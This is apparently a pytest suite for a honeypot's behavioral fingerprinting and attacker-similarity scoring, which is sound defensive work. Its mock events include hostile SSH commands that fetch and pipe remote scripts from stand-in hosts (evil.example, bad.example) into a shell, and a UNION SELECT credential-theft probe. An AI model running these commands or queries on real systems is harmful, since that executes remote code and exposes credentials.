"""Unit tests for behavioral feature extraction and similarity scoring (Step 1)."""

from __future__ import annotations

import json
import subprocess
import sys
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from uuid import UUID, uuid4

import pytest

from app.detection.fingerprinting import (
    DEFAULT_SIMILARITY_THRESHOLDS,
    SIMILARITY_DISCLAIMER,
    BehavioralFingerprint,
    SimilarityThresholds,
    SimilarityWeights,
    compare_fingerprints,
    extract_behavioral_fingerprint,
)


@dataclass
class _MockEvent:
    honeypot_id: str
    event_type: str
    timestamp_utc: datetime
    source_ip: str = "192.0.2.10"
    session_id: str | None = None
    severity: str = "low"
    details: object = None
    event_id: UUID | None = None

    def __post_init__(self) -> None:
        if self.event_id is None:
            self.event_id = uuid4()
        if self.details is None:
            self.details = {}


@dataclass
class _MockAlert:
    rule_id: str


def _http_scan_events(
    t0: datetime,
    *,
    source_ip: str = "192.0.2.10",
    honeypot_id: str = "http-honeypot",
    paths: tuple[str, ...] = ("/admin", "/.env", "/backup", "/wp-admin", "/api/config"),
    user_agent: str = "python-requests/2.31.0",
) -> list[_MockEvent]:
    return [
        _MockEvent(
            honeypot_id=honeypot_id,
            event_type="http_request",
            timestamp_utc=t0 + timedelta(seconds=i),
            source_ip=source_ip,
            details={
                "protocol": "http",
                "method": "GET",
                "path": path,
                "status_code": 404,
                "query_param_names": ["redirect"],
                "user_agent": user_agent,
            },
        )
        for i, path in enumerate(paths)
    ]


def _ssh_events(
    t0: datetime,
    *,
    source_ip: str = "192.0.2.10",
    honeypot_id: str = "ssh-decoy",
    usernames: tuple[str, ...] = ("root", "admin", "postgres"),
    command: str | None = "wget http://evil.example/a.sh; chmod +x a.sh",
) -> list[_MockEvent]:
    events = [
        _MockEvent(
            honeypot_id=honeypot_id,
            event_type="ssh_auth_attempt",
            timestamp_utc=t0 + timedelta(seconds=i),
            source_ip=source_ip,
            session_id="ssh-sess-1",
            details={"username": user, "auth_outcome": "failure"},
        )
        for i, user in enumerate(usernames)
    ]
    if command is not None:
        events.append(
            _MockEvent(
                honeypot_id=honeypot_id,
                event_type="ssh_command",
                timestamp_utc=t0 + timedelta(seconds=len(usernames)),
                source_ip=source_ip,
                session_id="ssh-sess-1",
                details={"username": "admin", "command": command},
            )
        )
    return events


def _db_events(
    t0: datetime,
    *,
    source_ip: str = "192.0.2.10",
    honeypot_id: str = "database-decoy",
    query: str = "SELECT id, email FROM users WHERE name = 'alice'",
) -> list[_MockEvent]:
    return [
        _MockEvent(
            honeypot_id=honeypot_id,
            event_type="db_query",
            timestamp_utc=t0,
            source_ip=source_ip,
            details={
                "database": "shopkart",
                "username": "dbadmin",
                "auth_outcome": "success",
                "executed": False,
                "query": query,
            },
        ),
        _MockEvent(
            honeypot_id=honeypot_id,
            event_type="db_query",
            timestamp_utc=t0 + timedelta(seconds=1),
            source_ip=source_ip,
            details={
                "database": "shopkart",
                "username": "dbadmin",
                "query": "SELECT tablename FROM pg_tables WHERE schemaname = 'public'",
            },
        ),
    ]


def test_http_feature_extraction() -> None:
    t0 = datetime(2099, 9, 1, 10, 0, tzinfo=timezone.utc)
    events = _http_scan_events(
        t0,
        paths=("/admin/42", "/.env", "/backup", "/wp-admin", "/items/550e8400-e29b-41d4-a716-446655440000"),
        user_agent="sqlmap/1.8#stable",
    )
    fp = extract_behavioral_fingerprint(events, alerts=[_MockAlert("D002")])

    assert fp.protocols == ("http",)
    assert fp.event_count == 5
    assert "http:method:GET" in fp.http_tokens
    assert "http:status_class:4xx" in fp.http_tokens
    assert "http:path:/admin/{id}" in fp.http_tokens
    assert "http:path:/items/{uuid}" in fp.http_tokens
    assert "http:path:/.env" in fp.http_tokens
    assert "http:qparam:redirect" in fp.http_tokens
    assert "http:ua:sqlmap" in fp.http_tokens
    assert "http:pattern:sensitive_path" in fp.http_tokens
    assert "http:pattern:unusual_path" in fp.http_tokens
    assert "http:pattern:path_scanning_burst" in fp.http_tokens
    assert "rule:D002" in fp.rule_deception_tokens
    assert "mitre:T1595.003" in fp.rule_deception_tokens


def test_ssh_feature_extraction() -> None:
    t0 = datetime(2099, 9, 1, 11, 0, tzinfo=timezone.utc)
    events = _ssh_events(t0, command="curl http://bad.example/drop.sh | sh; chmod 777 /tmp/x")
    events.append(
        _MockEvent(
            honeypot_id="ssh-decoy",
            event_type="ssh_auth_attempt",
            timestamp_utc=t0 + timedelta(seconds=10),
            details={"username": "admin", "auth_outcome": "success"},
        )
    )
    fp = extract_behavioral_fingerprint(events, alerts=[_MockAlert("S001"), _MockAlert("S002")])

    assert fp.protocols == ("ssh",)
    assert "ssh:user:root" in fp.ssh_tokens
    assert "ssh:user:postgres" in fp.ssh_tokens
    assert "ssh:auth:failure" in fp.ssh_tokens
    assert "ssh:auth:success" in fp.ssh_tokens
    assert "ssh:pattern:repeated_auth_failure" in fp.ssh_tokens
    assert "ssh:pattern:auth_fail_then_success" in fp.ssh_tokens
    assert "ssh:cmd_verb:curl" in fp.ssh_tokens
    assert "ssh:cmd_verb:sh" in fp.ssh_tokens
    assert "ssh:cmd_verb:chmod" in fp.ssh_tokens
    assert "ssh:meta:pipe" in fp.ssh_tokens
    assert "ssh:meta:semicolon" in fp.ssh_tokens
    assert "ssh:pattern:download_attempt" in fp.ssh_tokens
    assert "ssh:pattern:privilege_or_persistence" in fp.ssh_tokens
    assert "ssh:pattern:suspicious_command" in fp.ssh_tokens
    assert "mitre:T1110" in fp.rule_deception_tokens
    assert "mitre:T1059.004" in fp.rule_deception_tokens


def test_database_feature_extraction() -> None:
    t0 = datetime(2099, 9, 1, 12, 0, tzinfo=timezone.utc)
    events = _db_events(t0)
    events.append(
        _MockEvent(
            honeypot_id="database-decoy",
            event_type="db_query",
            timestamp_utc=t0 + timedelta(seconds=2),
            details={"database": "shopkart", "query": "SELECT 1 UNION SELECT username, password FROM credentials"},
        )
    )
    fp = extract_behavioral_fingerprint(events, alerts=[_MockAlert("DB001"), _MockAlert("DB002")])

    assert fp.protocols == ("database",)
    assert "db:target_db:shopkart" in fp.database_tokens
    assert "db:user:dbadmin" in fp.database_tokens
    assert "db:auth:success" in fp.database_tokens
    assert "db:executed:false" in fp.database_tokens
    assert "db:stmt:select" in fp.database_tokens
    assert "db:stmt:union_select" in fp.database_tokens
    assert "db:table_cat:users" in fp.database_tokens
    assert "db:table_cat:credentials" in fp.database_tokens
    assert "db:catalog:pg_tables" in fp.database_tokens
    assert "db:pattern:sensitive_table_access" in fp.database_tokens
    assert "db:pattern:system_catalog_enum" in fp.database_tokens
    assert "db:pattern:injection_probe" in fp.database_tokens
    assert "rule:DB001" in fp.rule_deception_tokens
    assert "rule:DB002" in fp.rule_deception_tokens
    # DB001 and DB002 remain unmapped in MITRE registry
    assert not any(tok.startswith("mitre:") for tok in fp.rule_deception_tokens)


def test_cross_protocol_feature_extraction_and_honeytoken_indicator() -> None:
    t0 = datetime(2099, 9, 1, 13, 0, tzinfo=timezone.utc)
    events = (
        _http_scan_events(t0, paths=("/admin", "/.env", "/backup"))
        + _ssh_events(t0 + timedelta(seconds=5), command="uname -a")
        + _db_events(t0 + timedelta(seconds=12))
    )
    fp = extract_behavioral_fingerprint(
        events,
        alerts=[_MockAlert("D002"), _MockAlert("S001"), _MockAlert("HTK001")],
    )

    assert fp.protocols == ("database", "http", "ssh")
    assert fp.honeypot_order == ("http-honeypot", "ssh-decoy", "database-decoy")
    assert fp.honeytoken_triggered is True
    assert "deception:honeytoken_triggered" in fp.rule_deception_tokens
    assert "http->ssh" in fp.sequence_bigrams
    assert "ssh->database" in fp.sequence_bigrams
    assert "cadence:burst_lt_2s" in fp.temporal_tokens
    assert "duration:lt_1m" in fp.temporal_tokens


def test_secrets_honeytokens_query_values_sql_literals_and_command_args_excluded() -> None:
    t0 = datetime(2099, 9, 1, 14, 0, tzinfo=timezone.utc)
    fake_htk = "htk_sim_" + "c" * 40
    secret_bearer = "super_secret_bearer_xyz123"
    secret_sql_pw = "UltraSecretDbPass999"
    secret_query_val = "QuerySecretValue777"
    secret_cmd_arg = "/tmp/TopSecretPayloadArg888"

    events = [
        _MockEvent(
            honeypot_id="http-honeypot",
            event_type="http_request",
            timestamp_utc=t0,
            details={
                "method": "GET",
                "path": f"/admin/users?api_key={secret_query_val}&htk={fake_htk}",
                "user_agent": f"curl/8.4 Authorization: Bearer {secret_bearer}",
                "headers": {"Cookie": "sessionid=DO_NOT_LEAK_COOKIE"},
                "mitre_mappings": [{"technique_id": "T1485"}],
                "rule_id": "HTK001",
                "honeytoken_triggered": True,
            },
        ),
        _MockEvent(
            honeypot_id="ssh-decoy",
            event_type="ssh_command",
            timestamp_utc=t0 + timedelta(seconds=2),
            details={
                "username": fake_htk,
                "command": f"cat {secret_cmd_arg} --password {secret_sql_pw}",
            },
        ),
        _MockEvent(
            honeypot_id="database-decoy",
            event_type="db_query",
            timestamp_utc=t0 + timedelta(seconds=4),
            details={
                "database": "prod_db",
                "username": "app_user",
                "query": (
                    f"SELECT * FROM users WHERE secret_note = '{secret_sql_pw}' "
                    f"AND token = '{fake_htk}'"
                ),
            },
        ),
    ]
    fp = extract_behavioral_fingerprint(events)
    dumped = json.dumps(fp.to_feature_vector())

    for forbidden in (
        fake_htk,
        secret_bearer,
        secret_sql_pw,
        secret_query_val,
        secret_cmd_arg,
        "DO_NOT_LEAK_COOKIE",
        "T1485",
    ):
        assert forbidden not in dumped

    assert "http:qparam:api_key" in fp.http_tokens
    assert "http:qparam:htk" in fp.http_tokens
    assert "ssh:user_redacted" in fp.ssh_tokens
    assert "ssh:cmd_verb:cat" in fp.ssh_tokens
    assert "db:stmt:select" in fp.database_tokens
    assert "db:table_cat:users" in fp.database_tokens
    # Sensor-supplied details cannot inject honeytoken_triggered or rule/MITRE metadata
    assert fp.honeytoken_triggered is False
    assert fp.rule_deception_tokens == ()


def test_similarity_calculation_and_different_ips() -> None:
    t0 = datetime(2099, 9, 2, 10, 0, tzinfo=timezone.utc)
    t1 = t0 + timedelta(days=3)

    session_a = extract_behavioral_fingerprint(
        _http_scan_events(t0, source_ip="192.0.2.10")
        + _ssh_events(t0 + timedelta(seconds=6), source_ip="192.0.2.10")
        + _db_events(t0 + timedelta(seconds=12), source_ip="192.0.2.10"),
        alerts=[_MockAlert("D002"), _MockAlert("S001"), _MockAlert("DB001")],
    )
    # Identical behavior from a completely different IP and time produces identical hash & 1.0 score
    session_b_exact = extract_behavioral_fingerprint(
        _http_scan_events(t1, source_ip="198.51.100.20")
        + _ssh_events(t1 + timedelta(seconds=6), source_ip="198.51.100.20")
        + _db_events(t1 + timedelta(seconds=12), source_ip="198.51.100.20"),
        alerts=[_MockAlert("D002"), _MockAlert("S001"), _MockAlert("DB001")],
    )

    assert session_a.signature_hash == session_b_exact.signature_hash
    res_exact = compare_fingerprints(session_a, session_b_exact)
    assert res_exact.comparable is True
    assert res_exact.similarity_score == 1.0
    assert res_exact.confidence == "high"
    assert res_exact.potentially_related is True
    assert SIMILARITY_DISCLAIMER in res_exact.explanation

    # Realistic variation across different IP (medium/high confidence without 1.0 match)
    session_b_variant = extract_behavioral_fingerprint(
        _http_scan_events(
            t1,
            source_ip="198.51.100.20",
            paths=("/admin", "/.env", "/phpmyadmin", "/wp-admin", "/api/config"),
        )
        + _ssh_events(
            t1 + timedelta(seconds=6),
            source_ip="198.51.100.20",
            usernames=("root", "admin", "ubuntu"),
        )
        + _db_events(t1 + timedelta(seconds=12), source_ip="198.51.100.20"),
        alerts=[_MockAlert("D002"), _MockAlert("S001"), _MockAlert("DB001")],
    )
    res_var = compare_fingerprints(session_a, session_b_variant)
    assert res_var.comparable is True
    assert res_var.similarity_score is not None and 0.70 <= res_var.similarity_score < 1.0
    assert res_var.confidence in {"medium", "high"}
    assert res_var.potentially_related is True
    assert set(res_var.matching_dimensions) >= {"protocols", "http", "ssh", "database"}
    assert res_var.differences
    assert "does not prove" in res_var.explanation.lower()


def test_missing_protocol_dimensions_handled_fairly() -> None:
    t0 = datetime(2099, 9, 3, 10, 0, tzinfo=timezone.utc)
    # Two SSH-only sessions must not be penalized because HTTP/DB are absent in both
    ssh_1 = extract_behavioral_fingerprint(_ssh_events(t0), alerts=[_MockAlert("S001")])
    ssh_2 = extract_behavioral_fingerprint(_ssh_events(t0 + timedelta(hours=1)), alerts=[_MockAlert("S001")])
    ssh_vs_ssh = compare_fingerprints(ssh_1, ssh_2)

    assert ssh_vs_ssh.comparable is True
    assert ssh_vs_ssh.similarity_score == 1.0
    dim_map = {d.dimension: d for d in ssh_vs_ssh.dimension_scores}
    assert dim_map["http"].status == "not_applicable"
    assert dim_map["database"].status == "not_applicable"

    # A multi-protocol session vs single-protocol session must penalize missing protocols
    multi = extract_behavioral_fingerprint(
        _http_scan_events(t0) + _ssh_events(t0 + timedelta(seconds=6)) + _db_events(t0 + timedelta(seconds=12)),
        alerts=[_MockAlert("D002"), _MockAlert("S001"), _MockAlert("DB001")],
    )
    mixed = compare_fingerprints(multi, ssh_1)
    assert mixed.comparable is True
    assert mixed.similarity_score is not None and mixed.similarity_score < 0.60
    mixed_dims = {d.dimension: d for d in mixed.dimension_scores}
    assert mixed_dims["http"].status == "one_sided"
    assert mixed_dims["database"].status == "one_sided"


def test_generic_token_suppression_and_minimum_signal_gate() -> None:
    t0 = datetime(2099, 9, 4, 10, 0, tzinfo=timezone.utc)
    # Only ubiquitous background tokens: GET / 200 Mozilla
    benign_a = extract_behavioral_fingerprint(
        [
            _MockEvent(
                honeypot_id="http-honeypot",
                event_type="http_request",
                timestamp_utc=t0 + timedelta(seconds=i),
                details={"method": "GET", "path": "/", "status_code": 200, "user_agent": "Mozilla/5.0"},
            )
            for i in range(4)
        ]
    )
    benign_b = extract_behavioral_fingerprint(
        [
            _MockEvent(
                honeypot_id="http-honeypot",
                event_type="http_request",
                timestamp_utc=t0 + timedelta(minutes=20, seconds=i),
                source_ip="198.51.100.99",
                details={"method": "GET", "path": "/", "status_code": 200, "user_agent": "Mozilla/5.0"},
            )
            for i in range(4)
        ]
    )

    generic_res = compare_fingerprints(benign_a, benign_b)
    assert generic_res.comparable is True
    assert generic_res.generic_only_suppressed is True
    assert generic_res.potentially_related is False
    assert generic_res.confidence == "low"
    assert generic_res.similarity_score is not None and generic_res.similarity_score <= 0.25

    # Below min_events threshold triggers insufficient_evidence
    tiny = extract_behavioral_fingerprint(_http_scan_events(t0, paths=("/admin", "/backup")))
    rich = extract_behavioral_fingerprint(_http_scan_events(t0))
    tiny_res = compare_fingerprints(tiny, rich)
    assert tiny_res.comparable is False
    assert tiny_res.similarity_score is None
    assert tiny_res.confidence == "insufficient_evidence"
    assert tiny_res.potentially_related is False


def test_confidence_levels_and_configurable_weights() -> None:
    t0 = datetime(2099, 9, 5, 10, 0, tzinfo=timezone.utc)
    fp_a = extract_behavioral_fingerprint(
        _http_scan_events(t0, paths=("/admin", "/.env", "/backup", "/wp-admin"), user_agent="nikto/2.1"),
        alerts=[_MockAlert("D002")],
    )
    # Disjoint paths and UA -> low similarity
    fp_b = extract_behavioral_fingerprint(
        _http_scan_events(
            t0 + timedelta(minutes=30),
            paths=("/phpinfo.php", "/server-status", "/.git", "/xmlrpc.php"),
            user_agent="ffuf/2.0",
        ),
        alerts=[_MockAlert("D002")],
    )
    low_res = compare_fingerprints(fp_a, fp_b)
    assert low_res.comparable is True
    assert low_res.confidence == "low"

    custom_thresholds = SimilarityThresholds(
        min_events=1,
        min_feature_tokens=1,
        low_score_threshold=0.40,
        medium_score_threshold=0.60,
        high_score_threshold=0.80,
    )
    custom_weights = SimilarityWeights(http=0.80, protocols=0.05, sequence_bigrams=0.05, ssh=0.0, database=0.0, temporal_cadence=0.05, rule_deception=0.05)
    assert isinstance(compare_fingerprints(fp_a, fp_b, weights=custom_weights, thresholds=custom_thresholds).similarity_score, float)

    with pytest.raises(ValueError):
        SimilarityWeights(http=-0.1)


def test_empty_malformed_events_and_determinism() -> None:
    empty_fp = extract_behavioral_fingerprint([])
    assert empty_fp.event_count == 0
    assert empty_fp.token_count == 0
    assert empty_fp.protocols == ()

    t0 = datetime(2099, 9, 6, 10, 0, tzinfo=timezone.utc)
    malformed = [
        _MockEvent(
            honeypot_id="http-honeypot",
            event_type="http_request",
            timestamp_utc=t0,
            details="not-a-dict",
        ),
        _MockEvent(
            honeypot_id="database-decoy",
            event_type="db_query",
            timestamp_utc=t0 + timedelta(seconds=1),
            details={"query": 12345, "executed": "yes"},
        ),
        _MockEvent(
            honeypot_id="ssh-decoy",
            event_type="ssh_auth_attempt",
            timestamp_utc=t0 + timedelta(seconds=2),
            details={"username": None, "auth_outcome": 99},
        ),
    ]
    malformed_fp = extract_behavioral_fingerprint(malformed)
    assert malformed_fp.event_count == 3
    assert isinstance(malformed_fp.signature_hash, str) and len(malformed_fp.signature_hash) == 64

    # Permuting input event order yields identical fingerprint & signature_hash
    normal_events = _http_scan_events(t0) + _ssh_events(t0 + timedelta(seconds=8))
    fp_forward = extract_behavioral_fingerprint(normal_events)
    fp_reversed = extract_behavioral_fingerprint(list(reversed(normal_events)))
    assert fp_forward.signature_hash == fp_reversed.signature_hash
    assert fp_forward.to_feature_vector() == fp_reversed.to_feature_vector()
    assert fp_forward.honeypot_order == fp_reversed.honeypot_order


@pytest.mark.parametrize(
    "import_sequence",
    [
        "import app.detection.fingerprinting; import app.services.evidence_service; import app.main",
        "import app.services.evidence_service; import app.detection.fingerprinting; import app.detection",
        "import app.schemas; import app.detection.fingerprinting; import app.detection.engine",
    ],
)
def test_no_circular_imports_across_import_orders(import_sequence: str) -> None:
    proc = subprocess.run(
        [sys.executable, "-c", import_sequence],
        capture_output=True,
        text=True,
        timeout=30,
    )
    assert proc.returncode == 0, f"Import failed ({import_sequence}): {proc.stderr}"
